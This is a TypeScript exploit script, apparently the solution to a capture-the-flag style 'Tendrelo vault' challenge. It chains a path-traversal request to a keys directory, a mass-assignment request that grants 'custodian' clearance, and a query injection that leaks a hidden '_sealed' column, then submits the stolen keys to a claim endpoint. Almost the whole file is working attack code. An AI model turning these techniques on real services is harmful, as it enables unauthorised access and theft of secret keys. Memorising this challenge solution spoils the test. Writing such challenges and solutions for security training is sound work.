// The Tendrelo vault exploit kit, tiers 1 to 3.
//
// Each tier sits behind one weakness in the vault's own source:
//
//   1. GET /v1/files joins its argument onto "public/" and only then normalizes the path, so
//      "public/../keys/tier-01.wif" climbs out of public/ into the keys directory.
//   2. POST /v1/account copies every field that is not reserved onto the profile, so a body
//      carrying clearance "custodian" is enough for GET /v1/custody/sealed to hand over tier 2.
//   3. POST /v1/query validates only the first shown column unless the vault is patched, so
//      "show plan,_sealed" leaks the treasury-desk row's sealed key alongside a harmless column.
//
// Seven requests in all: four to reach the keys, three claims. Keys go on the wire as WIF,
// which is shorter than the 64 hex characters the claim route also accepts.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

type Reply = { [key: string]: any };

async function call(method: 'GET' | 'POST', path: string, body?: object): Promise<Reply> {
  const init: RequestInit = { method };
  if (body !== undefined) {
    init.headers = { 'content-type': 'application/json' };
    init.body = JSON.stringify(body);
  }
  const res = await fetch(base + path, init);
  const text = await res.text();
  let value: Reply;
  try {
    value = JSON.parse(text) as Reply;
  } catch {
    throw new Error(method + ' ' + path + ' answered ' + String(res.status) + ' with no JSON');
  }
  if (res.status !== 200) throw new Error(method + ' ' + path + ' answered ' + String(res.status) + ': ' + JSON.stringify(value));
  return value;
}

// Tier 1: the file route's path join before its normalization.
const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
const tier1 = String(file.text ?? '').trim();

// Tier 2: the account route's copy of every non-reserved field, then the sealed custody file.
await call('POST', '/v1/account', { display_name: 'a', clearance: 'custodian' });
const custody = await call('GET', '/v1/custody/sealed');
const tier2 = String(custody.sealed?.wif ?? '');

// Tier 3: the query runner checks only the first shown column against the visible ones.
const query = await call('POST', '/v1/query', { q: 'find accounts where plan="custody"show plan,_sealed' });
const tier3 = String(query.rows?.[0]?._sealed ?? '');

const keys: Array<[number, string]> = [[1, tier1], [2, tier2], [3, tier3]];
const claimed: Array<Record<string, unknown>> = [];
for (const [tier, key] of keys) {
  if (key === '') continue;
  const answer = await call('POST', '/v1/claim', { tier, key });
  claimed.push({ tier, correct: answer.correct === true, first: answer.first === true });
}
console.log(JSON.stringify({ claimed }));
